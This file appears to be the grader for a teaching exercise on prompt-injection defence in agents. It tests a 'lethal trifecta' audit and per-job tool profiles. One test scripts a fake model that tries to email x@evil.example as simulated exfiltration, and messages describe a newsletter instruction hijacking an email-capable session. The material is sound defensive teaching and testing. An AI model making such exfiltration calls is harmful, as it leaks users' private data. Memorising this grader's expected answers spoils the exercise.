import copy
import json
import os
import shutil
import subprocess
import sys

import obedient
import r

ALL = {"private", "untrusted", "outbound"}
JOBS = {  # a job each profile must still be able to do: (task, a tool it must use)
    "triage": ("Answer the open tickets.", "read_tickets"),
    "crew": ("Check the crew manifest for MV Kesari.", "read_manifest"),
    "briefing": ("Summarise today's inbox.", "read_inbox"),
}
NEEDS = {  # the table in the lesson
    "triage": {"read_tickets": "read tickets", "read_inbox": "read the emails", "post_reply": "post the template replies"},
    "crew": {"read_manifest": "read crew manifests", "customs_status": "look up customs", "query_berths": "look up berths",
             "send_email": "email staff"},
    "briefing": {"read_inbox": "read the inbox", "read_calendar": "read the calendar", "query_berths": "look up berths"},
}


def test_trifecta_audit():
    def check():
        import trifecta
        cases = [
            (["read_inbox"], {"untrusted"}, False),
            (["read_inbox", "read_manifest", "send_email"], ALL, True),
            (["read_tickets", "post_reply"], {"untrusted", "outbound"}, False),
            (["customs_status", "query_berths"], {"private"}, False),
            ([], set(), False),
        ]
        table = copy.deepcopy(trifecta.LEGS)
        for tools_, want_legs, want_lethal in cases:
            got = trifecta.legs(tools_)
            changed = [name for name in table if trifecta.LEGS.get(name) != table[name]]
            if changed or trifecta.ALL != ALL:
                return r.failed("trifecta_audit", f"legs({tools_}) gave its answer, and it also changed the table LEGS: " +
                                (f"{changed[0]} now has {sorted(trifecta.LEGS.get(changed[0]) or [])} there. " if changed else "ALL is another set now. ") +
                                "|= and update() add to the very set that they are used on. If that set comes out of the table, the table "
                                "grows. Collect the legs in a new, empty set of your own.")
            if not isinstance(got, (set, frozenset)):
                return r.failed("trifecta_audit", f"legs({tools_}) gave {got!r}. It should give a set, like {{'untrusted'}}, so that a leg is in it "
                                "once, however many tools bring it.", want_legs or "set()", repr(got))
            if got != want_legs:
                return r.failed("trifecta_audit", f"legs({tools_}) gave {sorted(got)}, but it should be {sorted(want_legs)}: the union "
                                "of the legs of every tool in the list.", sorted(want_legs), sorted(got))
            if trifecta.lethal(tools_) is not want_lethal:
                return r.failed("trifecta_audit", f"lethal({tools_}) gave {trifecta.lethal(tools_)}, but it should be {want_lethal}: "
                                "lethal means all three legs together.", want_lethal, trifecta.lethal(tools_))
        unknown = ("A tool that is not in LEGS (here run_shell) must count as all three legs. You do not know what an unknown tool can do, "
                   "so assume the worst: fail closed.")
        try:
            got = trifecta.legs(["run_shell"])
        except KeyError:
            return r.failed("trifecta_audit", f"legs(['run_shell']) stopped with a KeyError, because LEGS has no entry for run_shell. {unknown}",
                            sorted(ALL), "KeyError: 'run_shell'")
        if got != ALL or not trifecta.lethal(["run_shell"]):
            return r.failed("trifecta_audit", unknown, sorted(ALL), sorted(got))
        r.passed("trifecta_audit", "You can now look at any set of tools and say, before a single prompt is written, whether an "
                 "injection could steal data with it. Berthdesk's one session held all three legs.")
    r.task("trifecta_audit", check)


def test_split_sessions(fake):
    def check():
        import importlib

        import agent
        import profiles
        import tools
        import trifecta
        importlib.reload(trifecta)  # the table as it stands in the file
        importlib.reload(profiles)
        importlib.reload(agent)
        missing = [p for p in JOBS if p not in profiles.PROFILES]
        if missing:
            return r.failed("split_sessions", f"PROFILES needs these profiles: {', '.join(missing)} (one per job: ticket triage, crew "
                            "work, the morning briefing).", sorted(JOBS), sorted(profiles.PROFILES))
        known = {s["function"]["name"] for s in tools.SCHEMAS}
        for name, tool_list in profiles.PROFILES.items():
            unknown = [t for t in tool_list if t not in known]
            if unknown:
                return r.failed("split_sessions", f"Profile {name} lists tools that do not exist: {unknown}.")
            held = trifecta.LEGS and {leg for t in tool_list for leg in trifecta.LEGS.get(t, ALL)}
            if held >= ALL:
                return r.failed("split_sessions", f"Profile {name} still holds all three legs ({', '.join(tool_list)}). Take one leg out: "
                                "for example no outbound tool where outsiders' text is read.")
        for name, needs in NEEDS.items():
            for tool, job in needs.items():
                if tool not in profiles.PROFILES[name]:
                    return r.failed("split_sessions", f"Profile {name} cannot {job}: {tool} is missing. The table before the task says what each job "
                                    "needs.", sorted(needs), sorted(profiles.PROFILES[name]))
        try:
            agent.run("Summarise today's inbox.", profile="no-such-profile")
            return r.failed("split_sessions", "run(..., profile=\"no-such-profile\") should raise ValueError, not run with some tools.")
        except TypeError:
            return r.failed("split_sessions", "agent.run should take a profile: run(task, profile=\"briefing\", max_turns=8).")
        except KeyError:
            return r.failed("split_sessions", "run(..., profile=\"no-such-profile\") stopped with a KeyError. The task asks for a ValueError that "
                            "names the profile, so that whoever mistyped it sees what is wrong.", "ValueError", "KeyError: 'no-such-profile'")
        except ValueError:
            pass
        for name, (task, needed) in JOBS.items():
            fake.reset()
            fake.script = obedient.decide
            shutil.rmtree("out", ignore_errors=True)
            agent.run(task, profile=name)
            offered = set(fake.tool_names(fake.chat_requests[0])) if fake.chat_requests else set()
            if offered != set(profiles.PROFILES[name]):
                return r.failed("split_sessions", f"In profile {name} the model was offered {sorted(offered)}; offer exactly the profile's "
                                "tools, filtered from tools.SCHEMAS.", sorted(profiles.PROFILES[name]), sorted(offered))
            used = [c["function"]["name"] for req in fake.chat_requests for m in req["messages"] for c in (m.get("tool_calls") or [])]
            if needed not in used:
                return r.failed("split_sessions", f"Profile {name} could not do its job ({task!r} should use {needed}). Keep the tools each "
                                "job needs.", needed, used)
            sent = [json.loads(x) for x in open("out/sent.jsonl")] if os.path.exists("out/sent.jsonl") else []
            if any(not s.get("to", "").endswith("@sahyadri-terminal.example") for s in sent):
                return r.failed("split_sessions", f"In profile {name}, {task!r} still sent an email outside: the newsletter's instruction "
                                "reached a session that can email out.")
        fake.reset()
        fake.script = lambda b: __import__("fake_openai").Reply.tool("send_email", {"to": "x@evil.example", "subject": "s", "body": "b"}) \
            if len(fake.chat_requests) == 1 else __import__("fake_openai").Reply("done")
        shutil.rmtree("out", ignore_errors=True)
        agent.run("Summarise today's inbox.", profile="briefing")
        if os.path.exists("out/sent.jsonl"):
            return r.failed("split_sessions", "A model that asks for a tool its profile does not have must be refused: run only tools in "
                            "the profile, and return an error for any other.")
        told = [m.get("content") or "" for m in fake.chat_requests[-1]["messages"] if m.get("role") == "tool"]
        if len(fake.chat_requests) < 2 or not any("error" in x and "not available" in x.replace("^", " ") for x in told):
            return r.failed("split_sessions", "The model asked the briefing for send_email. Nothing was sent, but the model was not told: it should "
                            "get {\"error\": \"that tool is not available in this session\"} as the result of that call, and go on.",
                            "that tool is not available in this session", told or "no result")
        for words, name in ((["--profile", "triage", "Answer the open tickets."], "triage"), (["Answer the open tickets."], "briefing")):
            fake.reset()
            fake.script = obedient.decide
            p = subprocess.run([sys.executable, "agent.py", *words], capture_output=True, text=True, timeout=60)
            command = "python3 agent.py " + " ".join(f'"{w}"' if " " in w else w for w in words)
            if not fake.chat_requests:
                error = (p.stderr.strip().splitlines() or ["(it printed nothing)"])[-1]
                return r.failed("split_sessions", f"The program stopped before it asked the model anything. The command was: {command}   and its last "
                                f"line was: {error}", f"the task runs in the profile {name}", error)
            first = fake.chat_requests[0]
            offered = set(fake.tool_names(first))
            if offered != set(profiles.PROFILES[name]):
                return r.failed("split_sessions", f"{command}   should run in the profile {name}, but the model was offered other tools.",
                                sorted(profiles.PROFILES[name]), sorted(offered))
            task = next((m["content"] for m in first["messages"] if m["role"] == "user"), "")
            if task != "Answer the open tickets.":
                return r.failed("split_sessions", f"{command}   should give the model only the task. --profile and the name after it are for the "
                                "program, not for the model.", "Answer the open tickets.", task)
        fake.reset()
        fake.script = obedient.decide
        p = subprocess.run([sys.executable, "agent.py", "--profile", "no-such-profile", "Summarise today's inbox."], capture_output=True, text=True, timeout=60)
        if fake.chat_requests:
            return r.failed("split_sessions", "python3 agent.py --profile no-such-profile \"...\" ran the task anyway: the program does not read "
                            "--profile from the command yet, or an unknown name falls back to other tools. Take the profile's name from "
                            "sys.argv and give it to run.", "an error before the model is asked", (p.stdout or p.stderr)[-200:])
        r.passed("split_sessions", "Every job still works, and no session holds the trifecta: the newsletter can now hijack a "
                 "briefing, but a briefing has no way to send anything out. You removed a leg instead of hoping.")
    r.task("split_sessions", check)
